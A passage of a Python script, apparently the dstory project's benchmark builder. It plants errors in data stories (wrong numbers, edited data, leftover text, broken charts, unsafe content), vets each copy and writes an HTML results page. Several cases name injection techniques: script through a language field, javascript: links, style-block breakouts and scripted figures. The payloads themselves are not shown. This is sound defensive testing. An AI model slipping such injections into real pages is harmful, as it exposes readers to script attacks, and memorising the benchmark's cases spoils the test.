         "A false multiple: \"grew to five times its level\" (#72)", c_grew_to),
    Case("times-what-it-was", "reported", "china",
         "A false multiple: \"five times what it was\" (#72)", c_what_it_was),
    Case("wrong-year-inside-range", "reported", "china",
         "A wrong year that is inside the data's range (#75)", c_year_inside),
    Case("wrong-year-in-claim-too", "reported", "china",
         "A wrong year edited into the claim as well as the text (#121)", c_year_both),
    Case("bare-wrong-level", "reported", "life",
         "A wrong level in the headline, with no change word (#75)", c_bare_level),
    Case("year-like-count", "reported", "china",
         "A figure from nowhere that looks like a year: \"1500 coal plants\" (#75)", c_year_like),
    # --- the data changed under the prose
    Case("data-row-edited", "data", "electricity", "One data value changed", c_row),
    Case("superlative-broken", "data", "life", "A data change makes \"the biggest\" false", c_rank),
    Case("tie-hidden", "data", "co2", "A data change makes \"the lowest\" a tie", c_tie),
    Case("claim-value-edited", "data", "china", "A claim's value edited by hand", c_value),
    Case("row-deleted", "data", "co2", "The row a claim is about is deleted", c_row_gone),
    Case("stale-bundle", "data", "china", "data.json edited after the HTML was built", c_stale_bundle,
         after_build=_stale_edit),
    # --- missing or left over
    Case("scaffold-title", "leftover", "china", "The scaffold title is still there", c_title),
    Case("todo-left", "leftover", "china", "A TODO left in the commentary", c_todo),
    Case("lorem-ipsum", "leftover", "co2", "Lorem ipsum left in a step", c_lorem),
    Case("template-slot", "leftover", "life", "Unfilled template slots", c_slot),
    Case("no-source", "leftover", "electricity", "No source given anywhere", c_nosource),
    Case("no-alt-text", "leftover", "china", "A chart with no alt text", c_noalt),
    Case("no-scenes", "leftover", "china",
         "Every scene gone: a title and a sources list (#130)", c_no_scenes),
    Case("vendor-download-failed", "leftover", "china",
         "Built with --vendor while the CDN refused downloads: the \"offline\" file has no "
         "charts offline (#131)", c_vendor_failed, after_build=_vendor_failed),
    # --- unsafe content
    Case("script-in-lang", "unsafe", "china", "Script injected through meta.lang", c_lang),
    Case("javascript-url", "unsafe", "china", "A javascript: link as a source URL", c_jsurl),
    Case("style-breakout", "unsafe", "china", "extra_css that closes its style block and runs script", c_css),
    Case("email-in-story", "unsafe", "co2", "A personal email address in the story", c_email),
    # --- broken or unreadable charts (browser)
    Case("script-error", "chart", "china", "The scene script throws", c_throw, browser=True),
    Case("wrong-column", "chart", "china", "The chart is pointed at a column that does not exist", c_column,
         browser=True),
    Case("blank-chart", "chart", "china", "The chart never draws", c_blank, browser=True),
    Case("tiny-text-phone", "chart", "china", "Chart text too small to read on a phone", c_tiny, browser=True),
    Case("label-off-chart", "chart", "china", "A label runs off the edge of the chart", c_offchart, browser=True),
    Case("proof-list-removed", "chart", "china",
         "A script removes the list of checked numbers at the end of the story (#76)",
         c_proof_list, browser=True),
    Case("labels-overlap", "chart", "china", "Two labels printed on top of each other", c_overlap, browser=True),
    Case("low-contrast", "chart", "electricity", "Chart text nearly invisible against the page",
         c_contrast, browser=True),
    Case("faded-labels", "chart", "electricity",
         "The labels of the series that are not highlighted, faded to 55% opacity",
         c_faded_labels, browser=True),
    Case("faded-annotation", "chart", "china", "An annotation added at 30% opacity",
         c_faded_annotation, browser=True),
    Case("label-lost-in-bar", "chart", "china", "A dark label drawn on a dark bar",
         c_label_in_bar, browser=True),
    Case("step-behind-chart", "chart", "co2",
         "On a phone, the active step's text is hidden behind the chart (#135)",
         c_step_behind, browser=True),
    Case("squeezed-chart", "chart", "china", "A chart squeezed into a sliver", c_squeeze, browser=True),
    Case("chart-wider-than-phone", "chart", "china",
         "A chart drawn at a fixed 900 px, wider than a phone", c_wide, browser=True),
    Case("number-rewritten-in-browser", "chart", "china",
         "A script changes a headline number in the browser, not in data.json", c_dom_number,
         browser=True),
    # --- a figure the author brought (#77)
    Case("figure-redrawn", "figure", "figure", "The figure file drawn again after the HTML was built",
         c_fig_redrawn, after_build=_redraw),
    Case("figure-no-alt", "figure", "figure", "A figure with no alt text", c_fig_noalt),
    Case("figure-with-script", "figure", "figure", "A figure file with a script inside", c_fig_script),
    Case("figure-text-as-outlines", "figure", "figure", "A figure whose labels are outlines, not text",
         c_fig_outlines),
    Case("figure-wrong-annotation", "figure", "figure", "A wrong year typed into the figure itself",
         c_fig_annotation),
    Case("figure-never-shown", "figure", "figure", "A scene script that never shows the figure",
         c_fig_never, browser=True),
    Case("figure-tiny-on-phone", "figure", "figure", "A wide figure with no drawing for phones",
         c_fig_tiny, browser=True),
    Case("figure-pale-line", "figure", "figure", "A figure kept as drawn, with a line too pale to see",
         c_fig_pale, browser=True),
    # --- a focus scene's camera misses (#79)
    Case("focus-misspelled-part", "focus", "focus", "A step names a part the chart does not have",
         c_focus_misspelled),
    Case("focus-part-missing-on-phones", "focus", "focus",
         "The drawing for phones lacks a part a step zooms to", c_focus_phone),
    Case("focus-too-close", "focus", "focus", "A scale that cuts off the part a step zooms to",
         c_focus_close, browser=True),
    Case("focus-lit-out-of-view", "focus", "focus", "A highlight on a part the camera is not on",
         c_focus_unseen, browser=True),
]


# ---------------------------------------------------------------- running

_BASE_CACHE: dict[str, tuple[dict[str, Any], dict[str, str]]] = {}


def base(name: str) -> tuple[dict[str, Any], dict[str, str]]:
    """A fresh copy of the drafted story and its scene scripts."""
    if name not in _BASE_CACHE:
        import pandas as pd

        import dstory
        b = BASES[name]
        d = dstory.draft(pd.read_csv(DATA / b["csv"]), title=b["title"], theme=b["theme"],
                         source=b["source"])
        story = copy.deepcopy(d.story)
        story["meta"]["published"] = "2026-12-13"       # fixed, so the page is reproducible
        if b.get("figure"):
            story["scenes"].append(figure_scene())
        if b.get("focus"):
            story["scenes"].append(focus_scene())
        _BASE_CACHE[name] = (story, dict(d.scenes or {}))
    story, scenes = _BASE_CACHE[name]
    return copy.deepcopy(story), dict(scenes)


def _messages(report: Any, bundle: Any = None) -> tuple[list[str], list[str]]:
    issues = [f"{d.name}: {i}" for d in report.dimensions for i in d.issues]
    notes = [f"{d.name}: {n}" for d in report.dimensions if not d.skipped for n in d.notes
             if not n.startswith("Screenshot saved")]          # bookkeeping, not a finding
    notes += [f"bundle: {w}" for w in (getattr(bundle, "warnings", None) or [])
              if not any(n.endswith(w) for n in notes)]      # vet already said it
    return issues, notes


_VIEWPORT = re.compile(r"viewport \d+x\d+: ")


def _key(msg: str) -> str:
    return _VIEWPORT.sub("", msg)


def _vet_project(project: Path, browser: bool) -> Any:
    import importlib
    vet_mod = importlib.import_module("dstory.vet")
    return vet_mod.vet(project / "dist" / "story.html", data=project / "data.json", browser=browser)


def run_base(name: str, tmp: Path, browser: bool) -> tuple[set[str], dict[str, Any]]:
    """Build the untouched story. It must pass; its notes are the baseline."""
    import dstory
    story, scenes = base(name)
    result = dstory.build(story, tmp / f"base-{name}", scenes=scenes, vet=True, browser=browser)
    issues, notes = _messages(result.report, result.bundle)
    if issues:
        raise RuntimeError(f"base story {name!r} does not vet clean: {issues}")
    return {_key(n) for n in notes}, {"size_kb": round(result.bundle.size_bytes / 1024, 1),
                                      "scenes": len(story["scenes"]), "claims": len(story["claims"])}


def run_case(case: Case, tmp: Path, baseline: set[str], browser: bool,
             strict: bool = False) -> dict[str, Any]:
    """`strict` builds and vets the copy with strict=True (#75): what the
    tests use to confirm each case's verdict under --strict."""
    import dstory
    from dstory.bundle import ClaimDriftError
    story, scenes = base(case.base)
    ctx = Ctx(story, scenes, extra={"dir": tmp / f"{case.id}-files"})
    case.apply(ctx)
    out = {"id": case.id, "group": case.group, "base": case.base, "error": case.error,
           "before": ctx.before, "after": ctx.after, "needs_browser": case.browser}
    project = tmp / case.id
    try:
        result = dstory.build(ctx.story, project, scenes=ctx.scenes, vet=True, browser=browser,
                              strict=strict or None)
    except ClaimDriftError as e:
        said = [ln.strip()[2:].strip() for ln in str(e).splitlines() if ln.strip().startswith("- ")]
        return {**out, "verdict": "blocked", "where": "the build refused to write the file",
                "said": said[:3] or [str(e)], "strict": "blocked"}
    except Exception as e:                       # schema validation and friends
        return {**out, "verdict": "blocked", "where": "the build refused to write the file",
                "said": [f"{type(e).__name__}: {str(e).strip()}"[:600]], "strict": "blocked"}
    report, bundle = result.report, result.bundle
    if case.after_build:
        case.after_build(project)
        report, bundle = _vet_project(project, browser), None
    issues, notes = _messages(report, bundle)
    new_notes = [n for n in notes if _key(n) not in baseline]
    if issues:
        seen, said = set(), []
        for i in issues:                         # one line per finding, not per viewport
            k = re.sub(r"\d+", "#", _key(i))
            if k not in seen:
                seen.add(k)
                said.append(i)
        in_browser = any(i.startswith(("Renders", "Visual")) or "viewport" in i or "scene '" in i
                         for i in issues) and case.browser
        return {**out, "verdict": "blocked",
                "where": "dstory vet failed it" + (", in a real browser" if in_browser else ""),
                "said": said[:2], "strict": "blocked"}
    if new_notes:
        return {**out, "verdict": "noted", "where": "built, with a note to the author",
                "said": new_notes[:2], "strict": strict_verdict("noted", new_notes)}
    return {**out, "verdict": "missed", "where": "built and vetted PASS, with no note", "said": [],
            "strict": "missed"}


def strict_verdict(verdict: str, notes: list[str]) -> str:
    """The verdict under `dstory vet --strict` (#75): strict fails exactly the
    notes of the number check (a number nothing accounts for, a change no
    claim checks, a claim tied to no real scene), so a case noted by one of
    them is blocked. Blocks and misses stay what they are."""
    from dstory.vet import STRICT_NOTES
    # A note reads "Data fidelity: Numbers nothing accounts for: ...".
    if verdict == "noted" and any(n.split(": ", 1)[-1].startswith(STRICT_NOTES) for n in notes):
        return "blocked"
    return verdict


def run_all(*, browser: bool, only: Optional[str] = None, tmp: Optional[Path] = None,
            select: Optional[Callable[[Case], bool]] = None) -> dict[str, Any]:
    """Run every case this environment can judge. Without a browser, the
    browser-only cases are left out (their verdict would be meaningless)."""
    import dstory
    own_tmp = tmp is None
    tmp = tmp or Path(tempfile.mkdtemp(prefix="dstory-evidence-"))
    cases = [c for c in CASES if (browser or not c.browser) and (only in (None, c.id))
             and (select is None or select(c))]
    baselines: dict[str, set[str]] = {}
    stories: dict[str, dict[str, Any]] = {}
    results = []
    try:
        for c in cases:
            if c.base not in baselines:
                baselines[c.base], stories[c.base] = run_base(c.base, tmp, browser)
            r = run_case(c, tmp, baselines[c.base], browser)
            results.append(r)
            print(f"  {r['verdict']:8} {c.id}", flush=True)
    finally:
        if own_tmp:
            shutil.rmtree(tmp, ignore_errors=True)
    return {"dstory": dstory.__version__, "browser": browser,
            "stories": {k: {**{kk: BASES[k][kk] for kk in ("csv", "title", "source", "about")}, **v}
                        for k, v in stories.items()},
            "cases": results}


# Report dimensions only a browser run fills in, and the notes a browser run
# files under a static dimension (it counts the mounts on the drawn page).
BROWSER_DIMS = ("Renders correctly", "Visual quality")
BROWSER_NOTES = ("chart mount(s) have no aria-label", "pointer check")


def from_browser(said: str) -> bool:
    dim, _, text = said.partition(": ")
    return (dim in BROWSER_DIMS or text.startswith("viewport ")
            or any(m in text for m in BROWSER_NOTES))


def refresh(with_browser: tuple[str, ...] = ()) -> dict[str, Any]:
    """The results of the last full run, with every case that needs no
    browser run again. For a machine that cannot hold the full run in memory,
    and for a change that only touches static checks. A chart case that has
    never been run needs a browser: name it in `with_browser` (--case) to
    run just that one in Chromium, or do the full run. CI re-runs every case
    against the page either way (tests/test_evidence.py)."""
    old = json.loads(RESULTS.read_text(encoding="utf-8"))
    recorded = {c["id"]: c for c in old["cases"]}
    if with_browser:
        unknown = set(with_browser) - {c.id for c in CASES if c.browser}
        if unknown:
            raise SystemExit(f"not a chart case: {', '.join(sorted(unknown))}")
        ran = run_all(browser=True, select=lambda c: c.id in with_browser)
        recorded.update({c["id"]: c for c in ran["cases"]})
    new = run_all(browser=False)
    fresh = {c["id"]: c for c in new["cases"]}
    cases = []
    for case in CASES:
        r, was = fresh.get(case.id), recorded.get(case.id)
        if r is None:
            if was is None:
                raise SystemExit(f"{case.id} needs a browser and has never been run: "
                                 "run the full rebuild once.")
            # A chart case recorded before strict verdicts were: its notes say.
            cases.append({**was, "strict": was.get("strict")
                          or strict_verdict(was["verdict"], was["said"])})
        elif was and was["verdict"] == r["verdict"]:
            # Keep what only the browser run could say (its own dimensions);
            # the static messages are today's, so a reworded note is not kept
            # in its old words.
            seen = set(r["said"])
            extra = [x for x in was["said"] if from_browser(x) and x not in seen]
            cases.append({**r, "said": r["said"] + extra})
        else:
            cases.append(r)
    return {"dstory": new["dstory"], "browser": True,
            # The base stories are built again either way: their size is today's.
            "stories": {**old.get("stories", {}), **new["stories"]}, "cases": cases}


def tally(cases: list[dict[str, Any]], key: str = "verdict") -> dict[str, int]:
    """Counts of each verdict; key="strict" counts them under --strict."""
    t = {"blocked": 0, "noted": 0, "missed": 0}
    for c in cases:
        t[c.get(key) or c["verdict"]] += 1
    return t


# ---------------------------------------------------------------- the page

def write_page(res: dict[str, Any]) -> None:
    esc = html_mod.escape
    cases, t = res["cases"], tally(res["cases"])
    ts = tally(cases, "strict")
    n = len(cases)
    chip = {"blocked": "Blocked", "noted": "Noted", "missed": "Missed"}

    def rows(group: str) -> str:
        out = []
        for c in (c for c in cases if c["group"] == group):
            said = "".join(f"<p class='said'>{esc(s)}</p>" for s in c["said"]) or \
                "<p class='said none'>Nothing. The story built and vetted PASS.</p>"
            out.append(
                f"<tr id='{esc(c['id'])}'><td><strong>{esc(c['error'])}</strong>"
                f"<span class='story'>{esc(res['stories'][c['base']]['title'])}</span></td>"
                f"<td><del>{esc(c['before'])}</del><ins>{esc(c['after'])}</ins></td>"
                f"<td><span class='chip {c['verdict']}'>{chip[c['verdict']]}</span>"
                f"<span class='where'>{esc(c['where'])}</span>"
                + ("<span class='where strict'>blocked with <code>--strict</code></span>"
                   if c.get("strict") == "blocked" and c["verdict"] != "blocked" else "")
                + f"</td><td>{said}</td></tr>")
        return "\n".join(out)

    sections = []
    for key, title, blurb in GROUPS:
        g = [c for c in cases if c["group"] == key]
        if not g:
            continue
        gt = tally(g)
        sections.append(
            f"<h2>{esc(title)}</h2><p>{esc(blurb)} <span class='count'>{gt['blocked']} blocked, "
            f"{gt['noted']} noted, {gt['missed']} missed, of {len(g)}.</span></p>"
            f"<div class='scroll'><table><thead><tr><th>The error</th><th>What changed</th>"
            f"<th>Verdict</th><th>What dstory said</th></tr></thead><tbody>\n{rows(key)}\n"
            f"</tbody></table></div>")
    stories = "\n".join(
        f"<li><strong>{esc(s['title'])}</strong> &middot; {esc(s['about'])} &middot; "
        f"<a href='data/{esc(s['csv'])}'>{esc(s['csv'])}</a> &middot; {s['scenes']} "
        f"scene{'s' if s['scenes'] != 1 else ''}, {s['claims']} checked claims, "
        f"{s['size_kb']:.0f} KB as one HTML file &middot; source: {esc(s['source'])}</li>"
        for s in res["stories"].values())
    missed = [c for c in cases if c["verdict"] == "missed"]
    missed_list = "".join(f"<li><a href='#{esc(c['id'])}'>{esc(c['error'])}</a></li>" for c in missed)
    page = f"""<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>dstory vetter benchmark: {n} planted errors</title>
<meta name="description" content="{n} errors planted in correct data stories: {t['blocked']} blocked, {t['noted']} noted, {t['missed']} missed.">
<link rel="canonical" href="https://dkedar7.github.io/dstory/evidence/">
<meta property="og:type" content="website">
<meta property="og:title" content="dstory vetter benchmark: {n} planted errors">
<meta property="og:description" content="{n} errors planted in correct data stories: {t['blocked']} blocked, {t['noted']} noted, {t['missed']} missed.">
<meta property="og:url" content="https://dkedar7.github.io/dstory/evidence/">
<meta property="og:image" content="https://dkedar7.github.io/dstory/agent/scene-countries.png">
<meta name="twitter:card" content="summary_large_image">
<style>
  :root {{ color-scheme: light; --ink: #1a1a1a; --mute: #5c5c5c; --line: #e4ded4; --bg: #faf7f2; }}
  body {{ margin: 0; padding: 3rem 1.25rem; background: var(--bg); color: var(--ink);
         font: 16px/1.55 system-ui, sans-serif; }}
  main {{ max-width: 68rem; margin: 0 auto; }}
  h1 {{ font-size: 2.1rem; line-height: 1.15; margin: 0 0 0.75rem; max-width: 24ch; }}
  h2 {{ font-size: 1.25rem; margin: 2.75rem 0 0.25rem; }}
  p {{ color: #333; max-width: 70ch; }}
  a {{ color: inherit; }}
  .tally {{ display: grid; grid-template-columns: repeat(auto-fit, minmax(9rem, 1fr)); gap: 0.75rem;
           margin: 1.5rem 0 0.5rem; max-width: 40rem; }}
  .tally div {{ background: #fff; border: 1px solid var(--line); border-radius: 6px; padding: 0.8rem 1rem; }}
  .tally b {{ display: block; font-size: 2rem; line-height: 1.1; }}
  .tally span {{ color: var(--mute); font-size: 0.9rem; }}
  .count, .story, .where {{ color: var(--mute); font-size: 0.85rem; }}
  .story, .where {{ display: block; margin-top: 0.2rem; }}
  .scroll {{ overflow-x: auto; }}
  table {{ border-collapse: collapse; width: 100%; background: #fff; border: 1px solid var(--line);
          font-size: 0.9rem; min-width: 46rem; }}
  th, td {{ text-align: left; vertical-align: top; padding: 0.7rem 0.8rem; border-top: 1px solid var(--line); }}
  thead th {{ border-top: 0; font-size: 0.78rem; text-transform: uppercase; letter-spacing: 0.04em;
             color: var(--mute); }}
  td:nth-child(1) {{ width: 22%; }} td:nth-child(2) {{ width: 28%; }} td:nth-child(3) {{ width: 14%; }}
  del, ins {{ display: block; text-decoration: none; padding: 0.15rem 0.4rem; border-radius: 3px;
             overflow-wrap: anywhere; }}
  del {{ background: #f3efe8; color: var(--mute); }}
  ins {{ background: #fdebd3; margin-top: 0.25rem; }}
  .chip {{ display: inline-block; padding: 0.1rem 0.55rem; border-radius: 999px; font-weight: 600;
          font-size: 0.8rem; border: 1px solid; }}
  .chip.blocked {{ background: #e3f1e6; border-color: #9cc7a5; color: #14532d; }}
  .chip.noted {{ background: #fdf3d1; border-color: #e0c870; color: #6b4e00; }}
  .chip.missed {{ background: #fbe3e1; border-color: #e3a29c; color: #7a1c14; }}
  .said {{ margin: 0 0 0.4rem; font: 0.8rem/1.45 ui-monospace, Consolas, monospace; color: #333;
          overflow-wrap: anywhere; max-width: none; }}
  .said.none {{ font-family: inherit; color: var(--mute); }}
  pre {{ background: #f3efe8; padding: 0.8rem 1rem; border-radius: 6px; overflow-x: auto; font-size: 0.82rem; }}
  footer {{ margin-top: 3rem; color: var(--mute); font-size: 0.85rem; }}
</style>
</head>
<body>
<main>
  <h1>We planted {n} errors in correct data stories. Here is what dstory said.</h1>
  <p>Four stories were drafted by <code>dstory draft</code> from public data. Two more are one
     of them with an extra scene: a matplotlib figure, and a focus scene whose camera moves over
     a matplotlib chart. Each one builds and vets clean. Then one error at a time was planted in a copy, the kind an author makes on a
     deadline: a flipped direction, a swapped digit, a data row changed after the prose was
     written, a label that runs off the chart. Every copy was built and vetted like any story.</p>
  <div class="tally">
    <div><b>{t['blocked']}</b><span>blocked: the build refused, or <code>dstory vet</code> failed the story</span></div>
    <div><b>{t['noted']}</b><span>noted: it built, and the author was told</span></div>
    <div><b>{t['missed']}</b><span>missed: dstory said nothing</span></div>
  </div>
  <p>That is {t['blocked'] + t['noted']} of {n} caught
     ({round(100 * (t['blocked'] + t['noted']) / n)}%). A note is weaker than a block: the story
     still builds, and the author has to read the note.</p>
  <p id="strict">With <code>dstory vet --strict</code> (or <code>build(strict=True)</code>, or
     <code>"strict": true</code> in <code>meta.vet</code>), a number or a change in the text that
     nothing accounts for fails instead of being noted. Then {ts['blocked'] - t['blocked']} of
     the {t['noted']} noted cases are blocked too: {ts['blocked']} of {n} blocked outright
     ({round(100 * ts['blocked'] / n)}%), {ts['noted']} noted, {ts['missed']} missed. Every story
     <code>dstory draft</code> writes passes <code>--strict</code>.</p>
  <p>The misses are listed like everything else. They are what the vetter cannot do yet:</p>
  <ul>{missed_list or "<li>None in this run.</li>"}</ul>

  <h2>The stories</h2>
  <ul>
{stories}
  </ul>
  <p>Data from <a href="https://ourworldindata.org">Our World in Data</a> (CC BY 4.0), trimmed to
     the rows used here. The CSVs are in <a href="data/">data/</a>.</p>
{"".join(sections)}

  <h2>Run it yourself</h2>
  <pre>git clone https://github.com/dkedar7/dstory && cd dstory
uv run --extra all python scripts/build_evidence.py</pre>
  <p>The script drafts the stories, plants each error, and rewrites this page and
     <a href="results.json">results.json</a>. A test in the repository re-runs the cases and
     fails when a verdict no longer matches this page, so it cannot quietly go out of date.
     Every case is a few lines in <code>scripts/build_evidence.py</code>: add one and see.</p>
  <footer>
    Last rebuilt with dstory {esc(res['dstory'])} &middot; headless Chromium at 1440, 768 and 390 px &middot;
    <a href="../index.html">docs</a> &middot; <a href="../drafted/index.html">drafted stories</a> &middot;
    <a href="https://github.com/dkedar7/dstory">dkedar7/dstory</a>
  </footer>
</main>
</body>
</html>
"""
    DOCS.mkdir(parents=True, exist_ok=True)
    (DOCS / "index.html").write_text(page, encoding="utf-8")
    RESULTS.write_text(json.dumps(res, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")
    print(f"  wrote {DOCS / 'index.html'} and {RESULTS.name}")


def main(argv: Optional[list[str]] = None) -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--static", action="store_true", help="no browser; print verdicts, write nothing")
    ap.add_argument("--only", help="run one case by id; write nothing")
    ap.add_argument("--refresh", action="store_true",
                    help="no browser; re-run the static cases, keep the recorded chart cases, write the page")
    ap.add_argument("--case", action="append", default=[], metavar="ID",
                    help="with --refresh: run this chart case in a browser too (repeatable)")
    args = ap.parse_args(argv)
    if args.case and not args.refresh:
        ap.error("--case goes with --refresh")
    if args.refresh:
        res = refresh(tuple(args.case))
        t = tally(res["cases"])
        print(f"{len(res['cases'])} cases: {t['blocked']} blocked, {t['noted']} noted, {t['missed']} missed")
        write_page(res)
        return 0
    if not args.static:
        import importlib
        ok, why = importlib.import_module("dstory.vet").browser_available()
        if not ok:
            print(f"No browser ({why}). Install it, or pass --static.", file=sys.stderr)
            return 2
    res = run_all(browser=not args.static, only=args.only)
    t = tally(res["cases"])
    print(f"{len(res['cases'])} cases: {t['blocked']} blocked, {t['noted']} noted, {t['missed']} missed")
    if args.only:
        print(json.dumps(res["cases"], indent=2, ensure_ascii=False))
    elif not args.static:
        write_page(res)
    return 0


if __name__ == "__main__":
    sys.exit(main())
